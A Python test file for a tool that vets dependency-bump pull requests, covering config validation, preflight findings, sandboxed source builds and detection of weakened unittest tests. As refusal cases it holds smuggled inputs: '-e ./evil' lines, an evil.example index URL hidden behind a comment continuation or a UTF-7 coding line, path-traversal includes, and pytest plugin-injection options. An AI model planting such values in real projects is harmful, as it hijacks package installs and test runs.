"""`.github/ddra.toml` on the base branch: how the tests are installed and run (ecosystems.python.repo_config), the
preflight rules around it (bumps outside the test environment, the constraints hash rule, the config and the
test script unchanged), the agent's write policy, and the sdists the install may build (unchanged from base)."""

from pathlib import Path
from typing import Any

import pytest

from ddra.ecosystems import dispatch
from ddra.ecosystems.python import repo_config, sdists
from ddra.ecosystems.python import requirements as reqs
from ddra.ecosystems.python.layout import Layout, Refusal
from ddra.ecosystems.python.sandbox import install_command
from ddra.sandbox.canonical_tree import CanonicalTree
from tests.unit.python.test_python_checks import no_github, pre  # noqa: F401 - the fixture is used by name

H1, H2, H3 = ("sha256:" + c * 64 for c in "abc")
CONFIG = """[install]
python = "3.12"
requirements = ["config/requirements-core.txt"]
constraints = ["constraints.txt"]

[test]
command = ["python", "-B", "scripts/ci-unittest.py", "--fast"]
"""
CORE = f"six==1.16.0 --hash={H1}\nattrs==25.1.0 --hash={H2}\n"
BASE = {
    ".github/ddra.toml": CONFIG,
    "pyproject.toml": '[project]\nname = "app"\nversion = "1"\nrequires-python = ">=3.12"\n',
    "config/requirements-core.txt": CORE,
    "constraints.txt": "six==1.16.0\nattrs==25.1.0\n",
    "scripts/ci-unittest.py": "import unittest\nunittest.main(module=None)\n",
    "evals/requirements.txt": f"rich==14.0.0 --hash={H3}\n",
    "app/__init__.py": "",
}


def reader(files: dict[str, str]) -> repo_config.Reader:
    return lambda rel: files[rel].encode() if rel in files else None


def test_the_config_decides_the_layout_and_the_test_command() -> None:
    found = dispatch.classify({k: v.encode() for k, v in BASE.items() if "/" not in k}, read=reader(BASE))
    assert found == Layout(
        "pip",
        "3.12",
        requirement_files=("config/requirements-core.txt",),
        hashed=True,
        hash_mode=True,
        constraint_files=("constraints.txt",),
        test_argv=("python", "-B", "scripts/ci-unittest.py", "--fast"),
        configured=True,
    )
    assert dispatch.test_cmd("pip", found) == "python -B scripts/ci-unittest.py --fast"
    assert found.install_inputs == ("config/requirements-core.txt", "constraints.txt")


def test_without_a_config_detection_is_unchanged() -> None:
    files = {"requirements.txt": f"six==1.16.0 --hash={H1}\n"}
    found = dispatch.classify({k: v.encode() for k, v in files.items()}, read=reader(files))
    assert found == Layout("pip", "3.12", requirement_files=("requirements.txt",), hashed=True, hash_mode=True)
    assert dispatch.test_cmd("pip", found) == "python -m pytest -q"


@pytest.mark.parametrize(
    ("change", "why"),
    [
        ({"[test]": "[test]\nshell = true"}, "unknown keys"),
        ({'command = ["python"': 'command = ["bash"'}, "argv list starting with python"),
        ({'"config/requirements-core.txt"': '"../etc/requirements.txt"'}, "not allowed"),
        ({'"config/requirements-core.txt"': '"config/missing-requirements.txt"'}, "does not exist"),
        ({'"config/requirements-core.txt"': '"config/core.txt"'}, "not a requirements file name"),
        ({'python = "3.12"': 'python = "3.9"'}, "is not one of"),
        ({"[install]": "[install]\nuv_lock = true"}, "exactly one of"),
        ({"[install]": '[install]\nextras = ["x"]'}, "uv_lock only"),
        ({"[install]": "[nope]\n[install]"}, "unknown tables"),
    ],
)
def test_a_config_that_cannot_be_used_is_refused_with_its_reason(change: dict[str, str], why: str) -> None:
    text = CONFIG
    for old, new in change.items():
        text = text.replace(old, new, 1)
    files = {**BASE, ".github/ddra.toml": text}
    found = dispatch.classify({k: v.encode() for k, v in files.items() if "/" not in k}, read=reader(files))
    assert isinstance(found, Refusal)
    assert found.code == "repo_config_invalid"
    assert why in found.detail


def test_a_named_requirements_file_is_audited_whole() -> None:
    files = {**BASE, "config/requirements-core.txt": CORE + "-e ./evil\n"}
    found = dispatch.classify({k: v.encode() for k, v in files.items() if "/" not in k}, read=reader(files))
    assert isinstance(found, Refusal)
    assert found.code == "requirements_option_refused"


def test_an_include_is_read_relative_to_the_including_file() -> None:
    files = {**BASE, "config/requirements-core.txt": "-r requirements-more.txt\n" + CORE,
             "config/requirements-more.txt": "rich==14.0.0\n"}  # fmt: skip
    found = dispatch.classify({k: v.encode() for k, v in files.items() if "/" not in k}, read=reader(files))
    assert isinstance(found, Layout)
    assert found.hashed is False  # the included file's line has no hash
    files["config/requirements-more.txt"] = "-e ./x\n"
    found = dispatch.classify({k: v.encode() for k, v in files.items() if "/" not in k}, read=reader(files))
    assert isinstance(found, Refusal)
    assert found.code == "requirements_option_refused"


def test_an_include_outside_the_repository_is_refused_even_if_the_reader_would_serve_it() -> None:
    files = {**BASE, "config/requirements-core.txt": "-r ../../outside.txt\n" + CORE, "../outside.txt": "six==1\n"}
    found = dispatch.classify({k: v.encode() for k, v in files.items() if "/" not in k}, read=reader(files))
    assert isinstance(found, Refusal)
    assert "not a file of the repository" in found.detail


def test_constraints_need_pins_but_no_hashes_and_do_not_unset_hashed() -> None:
    files = {**BASE, "constraints.txt": "six>=1\n"}
    found = dispatch.classify({k: v.encode() for k, v in files.items() if "/" not in k}, read=reader(files))
    assert isinstance(found, Refusal)
    assert found.code == "requirements_unpinned"


# Preflight on checkouts.


def test_a_bump_in_an_install_input_is_read_with_hashes(tmp_path: Path, no_github: None) -> None:  # noqa: F811
    head = {**BASE, "config/requirements-core.txt": CORE.replace("six==1.16.0", "six==1.17.0"),
            "constraints.txt": "six==1.17.0\nattrs==25.1.0\n"}  # fmt: skip
    out: dict[str, Any] = pre(tmp_path, BASE, head)
    assert out["findings"] == []
    assert out["bumps"] == [["six", "1.16.0", "1.17.0"]]
    assert out["test_cmd"] == "python -B scripts/ci-unittest.py --fast"


def test_an_unhashed_bump_in_an_installed_file_is_missing_integrity(tmp_path: Path, no_github: None) -> None:  # noqa: F811
    head = {**BASE, "config/requirements-core.txt": CORE.replace(f"six==1.16.0 --hash={H1}", "six==1.17.0")}
    assert "missing_integrity" in pre(tmp_path, BASE, head)["findings"]


def test_a_constraints_only_bump_needs_no_hash(tmp_path: Path, no_github: None) -> None:  # noqa: F811
    out = pre(tmp_path, BASE, {**BASE, "constraints.txt": "six==1.17.0\nattrs==25.1.0\n"})
    assert out["findings"] == []
    assert out["bumps"] == [["six", "1.16.0", "1.17.0"]]


def test_a_bump_outside_the_install_inputs_names_the_file(tmp_path: Path, no_github: None) -> None:  # noqa: F811
    head = {**BASE, "evals/requirements.txt": f"rich==14.1.0 --hash={H3}\n"}
    out = pre(tmp_path, BASE, head)
    assert out["findings"] == ["bump_outside_test_env"]
    assert out["details"][0].startswith("evals/requirements.txt: evals/requirements.txt changed")


@pytest.mark.parametrize("path", [".github/ddra.toml", "scripts/ci-unittest.py"])
def test_the_config_and_the_test_script_must_be_unchanged(tmp_path: Path, no_github: None, path: str) -> None:  # noqa: F811
    out = pre(tmp_path, BASE, {**BASE, path: BASE[path] + "\n# changed\n"})
    assert out["findings"] == ["repo_config_changed"]


def test_a_config_added_by_the_pr_is_refused(tmp_path: Path, no_github: None) -> None:  # noqa: F811
    base = {k: v for k, v in BASE.items() if k != ".github/ddra.toml"}
    base["requirements.txt"] = CORE
    out = pre(tmp_path, base, {**base, ".github/ddra.toml": CONFIG})
    assert out["findings"] == ["repo_config_changed"]


def test_the_agent_may_not_write_the_config_or_the_test_script(tmp_path: Path) -> None:
    for rel, text in BASE.items():
        (tmp_path / rel).parent.mkdir(parents=True, exist_ok=True)
        (tmp_path / rel).write_text(text)
    tree = CanonicalTree.from_dir(tmp_path)
    assert tree.test_cmd == "python -B scripts/ci-unittest.py --fast"
    for rel in ("scripts/ci-unittest.py", ".github/ddra.toml"):  # also refused by the base rules: this layer too
        assert "names it as part of how the tests run" in (tree.write_refusal(rel) or "")
    assert tree.write_refusal("app/core.py") is None


# Source builds: only sdists unchanged from base.

SDIST = "sha256:" + "d" * 64
LOCK = (
    'version = 1\n\n[[package]]\nname = "docopt"\nversion = "0.6.2"\n'
    'source = {{ registry = "https://pypi.org/simple" }}\n'
    'sdist = {{ url = "https://files.pythonhosted.org/packages/a2/55/docopt-{v}.tar.gz", hash = "{h}" }}\n'
)


def test_an_sdist_unchanged_from_base_may_be_built() -> None:
    lock = LOCK.format(v="0.6.2", h=SDIST).encode()
    pins = sdists.allowed(Layout("uv", "3.12"), {"uv.lock": lock}, {"uv.lock": lock})
    assert [(p.name, p.version, p.hashes) for p in pins] == [("docopt", "0.6.2", (SDIST,))]


@pytest.mark.parametrize(("version", "digest"), [("0.6.2", "sha256:" + "e" * 64), ("0.6.3", SDIST)])
def test_a_new_or_changed_sdist_is_not_built(version: str, digest: str) -> None:
    base = LOCK.format(v="0.6.2", h=SDIST).encode()
    head = LOCK.replace('version = "0.6.2"', f'version = "{version}"').format(v=version, h=digest).encode()
    assert sdists.allowed(Layout("uv", "3.12"), {"uv.lock": base}, {"uv.lock": head}) == []


def test_pip_pins_unchanged_from_base_are_candidates_and_includes_disable_builds() -> None:
    layout = Layout("pip", "3.12", requirement_files=("r.txt",), hashed=True)
    text = f"docopt==0.6.2 --hash={SDIST}\n".encode()
    assert [p.name for p in sdists.allowed(layout, {"r.txt": text}, {"r.txt": text})] == ["docopt"]
    with_include = b"-c pins.txt\n" + text
    assert sdists.allowed(layout, {"r.txt": with_include}, {"r.txt": with_include}) == []


def test_the_install_with_builds_fetches_first_and_uses_absolute_paths() -> None:
    layout = Layout("pip", "3.14", requirement_files=("config/requirements-core.txt",), hashed=True,
                    constraint_files=("constraints.txt",))  # fmt: skip
    pin = sdists.Pin("docopt", "0.6.2", (SDIST,))
    cmd = install_command(layout, "http://p:1", [pin])
    assert cmd.startswith("python3 -I -m venv /sandbox/venv && python3 -I -c ")
    assert "/sandbox/repo/config/requirements-core.txt && " in cmd
    assert f"-r {sdists.REQ_DIR}/0.txt -c /sandbox/repo/constraints.txt" in cmd
    plain = install_command(layout, "http://p:1")
    assert "-r /sandbox/repo/config/requirements-core.txt -c /sandbox/repo/constraints.txt" in plain
    assert "-I -c" not in plain


def test_the_build_runs_offline_from_the_fetched_files_only() -> None:
    script = sdists.build_script("/opt/ddra-build")
    assert "--no-index" in script
    assert "--no-build-isolation" in script
    assert "/opt/ddra-build/bin/python -I -m pip" in script
    assert f"-w {sdists.OUT_DIR}" in script
    assert "--offline --no-index --no-deps" in sdists.install_built_script("/sandbox/venv")


def test_the_build_cannot_write_the_venv_and_installs_only_after_the_check(monkeypatch: pytest.MonkeyPatch) -> None:
    from ddra.ecosystems.python import sandbox as py_sandbox
    from ddra.sandbox import volumes
    from ddra.sandbox.docker_runner import Completed, RunSpec

    seen: list[RunSpec] = []

    def fake_run(spec: RunSpec) -> Completed:
        seen.append(spec)
        return Completed(0, "", 1.0, False)

    monkeypatch.setattr(volumes, "recreate_owned", lambda *a, **k: None)
    monkeypatch.setattr(volumes, "remove", lambda *a: None)
    monkeypatch.setattr(py_sandbox, "run", fake_run)
    py_sandbox._build("img", "deps", "r1", 60, Completed(0, "", 1.0, False))
    build, install = seen
    assert [(m.target, m.read_only) for m in build.mounts] == [("/sandbox", True), (sdists.OUT_DIR, False)]
    assert [(m.target, m.read_only) for m in install.mounts] == [("/sandbox", False), (sdists.OUT_DIR, True)]
    assert build.network == install.network == "none"
    assert "not one of the pinned packages" in install.script  # the check runs before the install


@pytest.mark.parametrize(
    ("files", "ok"),  # ok: the expected error, "" when the wheels are accepted
    [
        (["docopt-0.6.2-py2.py3-none-any.whl"], ""),
        (["docopt-0.6.3-py2.py3-none-any.whl"], "not one of the pinned packages"),
        (["docopt-0.6.2-py2.py3-none-any.whl", "pytest-9.0.0-py3-none-any.whl"], "not one of the pinned packages"),
        ([], "did not produce a wheel"),
        (["docopt-0.6.2.tar.gz"], "not one of the pinned packages"),
    ],
)
def test_the_built_wheels_must_match_the_pins(tmp_path: Path, files: list[str], ok: str) -> None:
    import subprocess
    import sys

    (tmp_path / "sd").mkdir()
    (tmp_path / "out").mkdir()
    (tmp_path / "sd" / "built.json").write_text('[["docopt", "0.6.2"]]')
    for f in files:
        (tmp_path / "out" / f).write_bytes(b"")
    script = sdists.VERIFY_SCRIPT.replace(sdists.SDIST_DIR, str(tmp_path / "sd")).replace(
        f'"{sdists.OUT_DIR}"', f'"{tmp_path / "out"}"'
    )
    done = subprocess.run([sys.executable, "-I", "-c", script], capture_output=True, check=False)
    assert (done.returncode == 0) is (not ok), done.stderr
    assert ok.encode() in done.stderr


def test_the_fetch_script_reads_lines_with_the_audits_parser() -> None:
    namespace: dict[str, Any] = {}
    start = sdists.FETCH_SCRIPT.index("def comment_at(")
    end = sdists.FETCH_SCRIPT.index("def get(")
    exec("import re\n" + sdists.FETCH_SCRIPT[start:end], namespace)  # noqa: S102 - our own constant
    text = "# note \\\n-e ./evil\nsix==1.16.0 \\\n  --hash=sha256:aa\n"
    assert (
        namespace["logical_lines"](text) == reqs.logical_lines(text) == ["-e ./evil", "six==1.16.0   --hash=sha256:aa"]
    )


# The unittest forms of test weakening (a configured repo runs unittest through its own script).

UT = (
    "import unittest\n\n\nclass T(unittest.TestCase):\n    def test_a(self):\n"
    "        self.assertEqual(1, 1)\n        self.assertTrue(True)\n"
)


@pytest.mark.parametrize(
    ("old", "new", "code"),
    [
        ("    def test_a", "    @unittest.skip('x')\n    def test_a", "test_skip_added"),
        ("    def test_a", "    @unittest.skipIf(True, 'x')\n    def test_a", "test_skip_added"),
        ("    def test_a", "    @unittest.skipUnless(False, 'x')\n    def test_a", "test_skip_added"),
        ("    def test_a", "    @unittest.expectedFailure\n    def test_a", "test_skip_added"),
        ("        self.assertEqual", "        self.skipTest('x')\n        self.assertEqual", "test_skip_added"),
        (
            "        self.assertEqual",
            "        raise unittest.SkipTest('x')\n        self.assertEqual",
            "test_skip_added",
        ),
        ("        self.assertTrue(True)\n", "", "assertions_reduced"),
    ],
)
def test_unittest_weakening_is_caught(old: str, new: str, code: str) -> None:
    from ddra.security import py_integrity

    found = py_integrity.check(
        {"ext/tests/test_x.py": UT.encode()}, {"ext/tests/test_x.py": UT.replace(old, new).encode()}
    )
    assert code in {f.code for f in found}


@pytest.mark.parametrize(
    "hook", ["def setUpModule():\n    pass\n", "def load_tests(loader, tests, pattern):\n    return None\n"]
)
def test_a_new_file_with_a_unittest_module_hook_is_caught(hook: str) -> None:
    from ddra.security import py_integrity

    found = py_integrity.check({}, {"ext/tests/test_new.py": hook.encode()})
    assert "test_hook_added" in {f.code for f in found}


# Second checker, item 1d: only three forms of test command.


@pytest.mark.parametrize(
    "command",
    [
        '["python", "-m", "ext.run_tests"]',
        '["python", "-c", "import ext.run_tests"]',
        '["python", "-B", "-m", "ext.tests"]',
        '["python", "-m", "pytest", "-p", "ext.plugin"]',
        '["python", "-m", "pytest", "-pext.plugin"]',
        '["python", "ext/missing.py"]',
        '["python", "ext/data.txt"]',
        '["python"]',
        # Third checker, item 4: pytest options outside the allow-list, and script paths not in normal form.
        '["python", "-m", "pytest", "-o", "addopts=-pext.plug"]',
        '["python", "-m", "pytest", "--override-ini=addopts=-pext.plug"]',
        '["python", "-m", "pytest", "-qp", "ext.plug"]',
        '["python", "-m", "pytest", "-c", "ext/other.ini"]',
        '["python", "-m", "pytest", "--rootdir", "ext"]',
        '["python", "-m", "pytest", "--confcutdir=ext"]',
        '["python", "-m", "pytest", "--pyargs", "ext.mod"]',
        '["python", "-m", "pytest", "--import-mode=importlib"]',
        '["python", "-m", "pytest", "-W", "error::ext.W"]',
        '["python", "-m", "pytest", "../outside"]',
        '["python", "-m", "pytest", "ext//tests"]',
        '["python", "-m", "pytest", "--tb=evil"]',
        '["python", "-m", "unittest", "ext.run_tests"]',
        '["python", "-m", "unittest", "discover", "-s", "../x"]',
        '["python", "-m", "unittest", "discover", "ext"]',
        '["python", "-m", "unittest", "--catch-all"]',
        '["python", "scripts//ci-unittest.py"]',
        '["python", "scripts/./ci-unittest.py"]',
        '["python", "./scripts/ci-unittest.py"]',
    ],
)
def test_a_test_command_outside_the_allowed_forms_is_refused(command: str) -> None:
    files = {
        **BASE,
        ".github/ddra.toml": CONFIG.replace('["python", "-B", "scripts/ci-unittest.py", "--fast"]', command),
    }
    found = dispatch.classify({k: v.encode() for k, v in files.items() if "/" not in k}, read=reader(files))
    assert isinstance(found, Refusal), command
    assert found.code == "repo_config_invalid"


@pytest.mark.parametrize(
    "command",
    [
        '["python", "-m", "unittest", "discover", "-s", "ext"]',
        '["python3", "-B", "-m", "pytest", "-q", "ext"]',
        '["python", "-B", "scripts/ci-unittest.py", "--fast"]',
        '["python", "-m", "pytest", "-q", "-x", "-ra", "--tb=short", "-k", "not slow", "ext/tests::T"]',
        '["python", "-m", "unittest", "discover", "-s", "ext", "-t", ".", "-p", "test_*.py", "-v"]',
        '["python", "-m", "unittest", "ext.tests.test_versions", "-k", "nightly"]',
    ],
)
def test_the_three_allowed_forms_are_accepted(command: str) -> None:
    files = {
        **BASE,
        ".github/ddra.toml": CONFIG.replace('["python", "-B", "scripts/ci-unittest.py", "--fast"]', command),
    }
    found = dispatch.classify({k: v.encode() for k, v in files.items() if "/" not in k}, read=reader(files))
    assert isinstance(found, Layout), found


# Second checker, item 1b: pip's reading of comments and continuations, and pins that pip reads as paths.


def test_a_pr_that_hides_an_option_after_a_comment_is_refused(tmp_path: Path, no_github: None) -> None:  # noqa: F811
    hidden = CORE + "# mirror \\\n--index-url https://evil.example/simple\n"
    out = pre(tmp_path, BASE, {**BASE, "config/requirements-core.txt": hidden})
    assert out["findings"] == ["requirements_option_refused"]


# Third checker, item 2: pip decodes with a BOM or a PEP 263 coding line before UTF-8.
UTF7 = "# -*- coding: utf-7 -*-\n" + CORE.replace("\n", " # +AAo--e /sandbox/repo/evil\n", 1)
ESCAPED = "# coding: unicode_escape\n" + CORE.replace("\n", " # \\n--index-url https://evil.example/simple\n", 1)


@pytest.mark.parametrize("side", ["base", "head"])
@pytest.mark.parametrize("text", [UTF7, ESCAPED, "\n#coding=latin-1\n" + CORE, "\ufeff" + CORE])
def test_a_requirements_file_pip_may_decode_otherwise_is_refused(
    tmp_path: Path,
    no_github: None,  # noqa: F811
    side: str,
    text: str,
) -> None:
    changed = {**BASE, "config/requirements-core.txt": text}
    out = pre(tmp_path, changed if side == "base" else BASE, changed if side == "head" else BASE)
    assert out["findings"] == ["requirements_encoding"]


@pytest.mark.parametrize(
    ("data", "text"),
    [(b"six==1.0\n", "six==1.0\n"), (b"a==1\nb==1\n# coding: x on line 3\n", "a==1\nb==1\n# coding: x on line 3\n")],
)
def test_plain_utf8_decodes_as_pip_would(data: bytes, text: str) -> None:
    assert reqs.decode(data) == text


@pytest.mark.parametrize("data", [b"\xff\xfesix", b"six==1.0 # caf\xe9\n", b"x\ncoding:utf-8\n"])
def test_a_bom_bad_bytes_or_a_second_line_declaration_is_refused(data: bytes) -> None:
    assert reqs.decode(data) is None


@pytest.mark.parametrize("pin", ["six==1.16.0.zip", "six==1.16.0.whl", "six==1.16.0.tar.gz", "six==latest"])
def test_a_pin_that_is_not_a_pep440_version_is_not_a_registry_pin(pin: str) -> None:
    assert reqs.parse_line(pin).version is None  # type: ignore[union-attr]
    assert reqs.parse_line(pin).direct is True  # type: ignore[union-attr]


# Second checker, item 2: hash mode is per project; constraints install nothing only under hash mode.

NESTED = {
    "requirements.txt": f"-r deps/base.txt\nidna==3.7 --hash={H2}\n",
    "deps/base.txt": f"six==1.16.0 --hash={H1}\n",
    ".github/ddra.toml": '[install]\npython = "3.12"\nrequirements = ["requirements.txt"]\n',
    "scripts/ci-unittest.py": "",
}


def test_k3d_a_hash_dropped_in_a_nested_file_is_missing_integrity(tmp_path: Path, no_github: None) -> None:  # noqa: F811
    head = {
        **NESTED,
        "requirements.txt": NESTED["requirements.txt"].replace("3.7", "3.10"),
        "deps/base.txt": "six==1.17.0\n",
    }
    out = pre(tmp_path, NESTED, head)
    assert out["findings"] == ["missing_integrity"]
    assert out["details"][0].startswith("deps/base.txt:")


def test_a_nested_file_is_an_install_input_whatever_its_name(tmp_path: Path, no_github: None) -> None:  # noqa: F811
    head = {**NESTED, "deps/base.txt": f"six==1.17.0 --hash={H3}\n"}
    out = pre(tmp_path, NESTED, head)
    assert out["findings"] == []
    assert out["bumps"] == [["six", "1.16.0", "1.17.0"]]


def test_k1_a_constraint_bump_in_a_project_without_hashes_needs_a_hash(
    tmp_path: Path,
    no_github: None,  # noqa: F811
) -> None:
    base = {"requirements.txt": "-c constraints.txt\nrequests==2.32.3\n", "constraints.txt": "urllib3==2.2.3\n"}
    out = pre(tmp_path, base, {**base, "constraints.txt": "urllib3==2.3.0\n"})
    assert out["findings"] == ["missing_integrity"]


def test_k2_a_constraint_on_a_package_never_installed_is_no_bump(tmp_path: Path, no_github: None) -> None:  # noqa: F811
    base = {"requirements.txt": f"-c constraints.txt\nsix==1.16.0 --hash={H1}\n", "constraints.txt": "urllib3==2.2.3\n"}
    out = pre(tmp_path, base, {**base, "constraints.txt": "urllib3==2.3.0\n"})
    assert out["findings"] == []
    assert out["bumps"] == []


def test_k4_a_file_included_with_r_from_constraints_is_read_as_requirements() -> None:
    files = {
        "requirements.txt": f"-c c.txt\nsix==1.16.0 --hash={H1}\n",
        "c.txt": "-r more.txt\n",
        "more.txt": "idna==3.7\n",
    }
    found = dispatch.classify({k: v.encode() for k, v in files.items() if "/" not in k}, read=reader(files))
    assert isinstance(found, Layout)
    assert found.included == ("c.txt", "more.txt")
    assert found.included_constraints == ("c.txt",)
    assert found.hashed is False  # more.txt's line is a requirement without a hash


def test_a_bump_in_a_nested_file_of_a_project_without_hashes_needs_a_hash(
    tmp_path: Path,
    no_github: None,  # noqa: F811
) -> None:
    base = {**NESTED, "requirements.txt": "-r deps/base.txt\nidna==3.7\n", "deps/base.txt": "six==1.16.0\n"}
    out = pre(tmp_path, base, {**base, "deps/base.txt": "six==1.17.0\n"})
    assert out["findings"] == ["missing_integrity"]
    assert out["details"][0].startswith("deps/base.txt: six==1.17.0: no --hash")


def test_the_linear_comment_scan_matches_pips_regex() -> None:
    import random
    import re

    pip_comment = re.compile(r"(^|\s+)#.*$")  # pip._internal.req.req_file.COMMENT_RE (25.0.1, 26.3)
    rng = random.Random(7)  # noqa: S311 - a fixed corpus, not secrets
    for _ in range(20_000):
        line = "".join(rng.choice(" \t#ab\\\u00a0\x1f") for _ in range(rng.randint(0, 12)))
        m = pip_comment.search(line)
        assert reqs.comment_at(line) == (m.start() if m else -1), repr(line)


@pytest.mark.parametrize("script", ["scripts//ci.py", "scripts/./ci.py", "./scripts/ci.py", "scripts/ci.py/"])
def test_a_script_path_not_in_normal_form_is_refused_even_when_the_reader_normalises(script: str) -> None:
    import posixpath

    def normalising(path: str) -> bytes | None:  # as reading from a checkout does: the OS collapses `//` and `/./`
        return b"print('ok')\n" if posixpath.normpath(path) == "scripts/ci.py" else None

    with pytest.raises(repo_config.ConfigError):
        repo_config._check_form(("python", script), normalising)
    repo_config._check_form(("python", "scripts/ci.py"), normalising)  # the normal form is accepted
